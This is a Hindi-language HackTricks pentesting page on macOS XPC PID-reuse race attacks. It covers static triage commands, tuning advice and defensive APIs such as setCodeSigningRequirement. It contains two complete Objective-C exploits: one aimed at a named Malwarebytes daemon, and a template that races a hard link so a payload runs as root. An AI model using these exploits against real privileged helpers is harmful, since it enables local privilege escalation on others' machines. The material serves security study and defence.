# <span class="translation-source-anchor" id="macos-pid-reuse"></span>macOS PID का पुनः उपयोग

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>PID का पुनः उपयोग

जब कोई macOS **XPC सेवा** प्राप्त संदेश से जुड़े क्रेडेंशियल का उपयोग करने के बजाय **PID** को हल करके कॉलर को प्रमाणित करती है, तो वह PID पुनः उपयोग हमले की चपेट में आ सकती है। व्यावहारिक तरीका PID नेमस्पेस के चक्र पूरा होने की प्रतीक्षा करना नहीं है: हमलावर एक XPC अनुरोध भेजता है और तुरंत **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** को `POSIX_SPAWN_SETEXEC` के साथ कॉल करता है, हमलावर की प्रक्रिया छवि को **PID बनाए रखते हुए किसी अनुमत बाइनरी से बदल देता है**।<sup>[[1]](#references)[[2]](#references)</sup>

यदि सर्वर अनुरोध को कतार से निकालने के बाद ही कोड-साइनिंग, एंटाइटलमेंट, पथ या मूल-प्रक्रिया की जाँच के लिए उस संख्यात्मक PID को किसी चालू प्रक्रिया से जोड़ता है, तो उसे संदेश भेजने वाली प्रक्रिया के बजाय प्रतिस्थापन बाइनरी दिखाई देती है। `POSIX_SPAWN_START_SUSPENDED` जाँच के दौरान विश्वसनीय प्रतिस्थापन को चालू और स्थिर रखता है।<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>वास्तव में किस चीज़ पर दौड़ लगती है

कमज़ोर अनुक्रम केवल “PID दोहराए जा सकते हैं” वाली बात नहीं, बल्कि **संदेश-पहचान संबंधी TOCTOU** है:<sup>[[1]](#references)[[2]](#references)</sup>

1. हमलावर प्रक्रिया XPC कनेक्शन स्थापित करती है या उसे फिर से शुरू करती है और विशेषाधिकार-प्राप्त अनुरोध कतार में रखती है।
2. सेवा द्वारा कनेक्शन के PID को `SecCodeRef` या किसी अन्य प्रक्रिया ऑब्जेक्ट में बदलने से पहले, हमलावर `POSIX_SPAWN_SETEXEC` का उपयोग करके उसी प्रक्रिया को किसी अनुमोदित निष्पादन योग्य से बदल देता है।
3. सेवा उस PID से वर्तमान में जुड़ी अनुमोदित छवि को सत्यापित करती है, फिर पहले से कतार में रखे हमलावर-नियंत्रित अनुरोध को आगे भेजती है।

प्राधिकरण डेटा प्रवाह में PID तक पहुँचाने वाला कोई भी माध्यम संदेहास्पद है: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid`, या `audit_token_to_pid` के बाद `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)`, या कोई कस्टम हस्ताक्षर सत्यापक। केवल लॉगिंग के लिए इस्तेमाल किया गया PID पर्याप्त नहीं है; पुष्टि करें कि वह अनुमति/अस्वीकृति के निर्णय तक पहुँचता है। त्रुटि वाले रास्तों की भी जाँच करें: पहले ऑडिट-टोकन से खोजने की कोशिश करना, लेकिन विफल होने पर **PID पर वापस जाना** , उसी दौड़ की स्थिति फिर पैदा करता है। यह फ़ॉलबैक पैटर्न Intego की विशेषाधिकार-प्राप्त XPC सेवाओं के 2026 के विश्लेषण में दिखाई दिया।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>तेज़ स्थैतिक और डायनेमिक प्रारंभिक जाँच

कनेक्शन हैंडलर से शुरू करें और PID बनाने वाली हर कॉल का पता लगाएँ कि वह कोड-साइनिंग, एंटाइटलमेंट, निष्पादन योग्य पथ या संस्करण की जाँच तक कैसे पहुँचती है। ये कमांड किसी संभावित हेल्पर की त्वरित शुरुआती जाँच करते हैं; स्ट्रिप की गई बाइनरी में भी अक्सर इम्पोर्ट किए गए सिंबल, Objective-C सिलेक्टर या निदान-संबंधी स्ट्रिंग मिल जाती हैं:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

नियंत्रित परीक्षण के दौरान, PID स्रोत और उसके सत्यापक—दोनों पर ब्रेकपॉइंट लगाएँ या हुक करें। `xpc_connection_get_pid` या `-processIdentifier` पर हिट मिलना सिर्फ़ एक सुराग है; उपयोगी प्रमाण यह है कि अनुरोध प्राप्त होने के बाद **उसी पूर्णांक** को बाद में खोजा गया। Frida, अनुप्रयोग-विशिष्ट सत्यापक और विशेषाधिकार-प्राप्त सिलेक्टर पर भी हुक लगा सकता है, ताकि यह मापा जा सके कि PID की दौड़ जीतने पर सिलेक्टर निष्पादित होता है या नहीं।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>एक्सप्लॉइट का उदाहरण

अगर आपको **`shouldAcceptNewConnection`** फ़ंक्शन या उसके द्वारा बुलाए गए किसी फ़ंक्शन में **कॉल होता हुआ** **`processIdentifier`** और **`auditToken`** को कॉल न होता हुआ मिले। इसका बहुत संभवतः मतलब है कि यह **प्रोसेस PID का सत्यापन** कर रहा है, ऑडिट टोकन का नहीं।\
उदाहरण के लिए, इस छवि में (संदर्भ से ली गई):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

एक्सप्लॉइट के दो हिस्से देखने के लिए इस उदाहरण एक्सप्लॉइट को देखें (यह भी संदर्भ से लिया गया है):<sup>[[1]](#references)</sup>

- एक जो **कई फ़ोर्क बनाता है**
- **हर फ़ोर्क** **पेलोड** को XPC सेवा को **भेजेगा** , और संदेश भेजने के तुरंत बाद **`posix_spawn`** चलाएगा।

> [!CAUTION]
> Objective-C प्रोसेस से `fork()` के साथ रेस करते समय, एक्सप्लॉइट को `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` एक्सपोर्ट करके लॉन्च करें या `__objc_fork_ok` मार्कर एम्बेड करें:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
RC का एक्सप्लॉइट करने के लिए बच्चों को लॉन्च करने हेतु **`NSTasks`** और आर्ग्युमेंट का इस्तेमाल करने वाला पहला विकल्प

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
यह उदाहरण **`fork`** का सीधे इस्तेमाल करके **PID रेस कंडीशन का एक्सप्लॉइट करने वाले बच्चे** लॉन्च करता है, और फिर **हार्ड लिंक के ज़रिए दूसरी रेस कंडीशन का एक्सप्लॉइट करता है:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>रेस को दोहराने योग्य बनाना

काम करने वाले PID-पुनःउपयोग एक्सप्लॉइट और हाल के विशेषाधिकार-प्राप्त हेल्पर परीक्षणों में निम्नलिखित ट्यूनिंग बिंदु बार-बार सामने आते हैं:<sup>[[1]](#references)[[3]](#references)</sup>

- अनुरोध भेजें और तुरंत `posix_spawn` कॉल करें; जवाब का इंतज़ार **न** करें। इमेज बदलने के बाद सर्वर द्वारा PID खोजे जाने के समय तक अनुरोध कतार में पहुँच चुका होना चाहिए।
- `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED` को साथ रखें। पहला फ़्लैग रेस कर रही प्रोसेस का PID बनाए रखता है; दूसरा सत्यापन से पहले वैध टार्गेट को बाहर निकलने या स्थिति बदलने से रोकता है।
- कम समय तक चलने वाले कई रेसर इस्तेमाल करें और कनेक्शन/अनुरोध/exec का पूरा क्रम फिर से आज़माएँ। इष्टतम संख्या टार्गेट पर निर्भर करती है; बहुत ज़्यादा बच्चे सेवा को धीमा कर सकते हैं और विंडो को और खराब कर सकते हैं।
- बदले गए प्रोग्राम को सर्वर की **पूरी** आवश्यकता पूरी करनी होगी। जहाँ संभव हो, वैध क्लाइंट बाइनरी का पुनः उपयोग करें और पहले `codesign -d -r- "/path/to/client.app"` से उसकी निर्धारित आवश्यकता जाँचें।
- पहले किसी अहानिकर एक्सपोर्ट किए गए selector या केवल-पढ़ने वाले method को कॉल करें। इससे प्रमाणीकरण में सफल होने और बाद के विशेषाधिकार-प्राप्त प्रिमिटिव का सफलतापूर्वक एक्सप्लॉइट करने के बीच फ़र्क स्पष्ट होता है।

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>PID ब्रिज से बचना

macOS 13+ पर, Foundation `-[NSXPCConnection setCodeSigningRequirement:]` उपलब्ध कराता है। पीयर की आवश्यकता ठीक एक बार और **पहले** `resume` सेट करें; गलत फ़ॉर्मैट वाली आवश्यकता स्ट्रिंग से अपवाद (या Swift की fatal error) आती है, और ऐसी आवश्यकता पूरी न करने वाले पीयर का संदेश कनेक्शन को अमान्य कर देता है। इससे XPC, एप्लिकेशन कोड द्वारा PID खोजे बिना पीयर की कोड पहचान लागू कर सकता है।<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

macOS 26+ पर आधुनिक लो-लेवल लिस्नर API के लिए, `xpc_listener_set_peer_requirement` लिस्नर निष्क्रिय होने के दौरान मान्य किया गया `xpc_peer_requirement_t` लागू करता है। XPC उन अनुरोधों को छोड़ देता है जो इसे पूरा नहीं करते; लिस्नर से बनाए गए पीयर सेशन इसे **विरासत में** नहीं पाते, इसलिए जब ऐसे सेशन विशेषाधिकार-प्राप्त कार्रवाइयों की अनुमति देते हों, तो उन पर भी उपयुक्त सेशन आवश्यकता लागू करें।<sup>[[7]](#references)</sup>

> [!WARNING]
> वास्तविक `SecCode` लुकअप के लिए ऑडिट टोकन कॉपी करके फिर उसे PID में बदलकर इसे “ठीक” न करें। प्राधिकरण निर्णय तक ऑडिट-टोकन से प्राप्त पहचान बनाए रखें, या शुरू से अंत तक XPC पीयर-रिक्वायरमेंट API का उपयोग करें।<sup>[[2]](#references)[[6]](#references)</sup> कनेक्शन-व्यापी ऑडिट-टोकन API में एक अलग प्रकार की रेस भी होती है, जिसकी चर्चा [macOS xpc_connection_get_audit_token अटैक](macos-xpc_connection_get_audit_token-attack.md) में की गई है।

## <span class="translation-source-anchor" id="other-examples"></span>अन्य उदाहरण

- [**Intego X9: आपका macOS एंटीवायरस PID पर भरोसा क्यों न करे**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - एक AV के विशेषाधिकार-प्राप्त हेल्पर पर LPE, जो क्लाइंट की पहचान PID से करता था।<sup>[[3]](#references)</sup>
- [**macOS में विशेषाधिकार बढ़ाने के लिए GOG Galaxy XPC सेवा का शोषण**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe Reborn (भाग II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [XPC शोषण सीखें - भाग 2: PID को ना कहें!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [PID पर भरोसा न करें! एक साधारण लॉजिक बग की कहानियाँ और उसे कहाँ खोजें - Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: आपका macOS एंटीवायरस PID पर भरोसा क्यों न करे](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [macOS में विशेषाधिकार बढ़ाने के लिए GOG Galaxy XPC सेवा का शोषण](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe Reborn (भाग II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple डेवलपर — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple डेवलपर — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
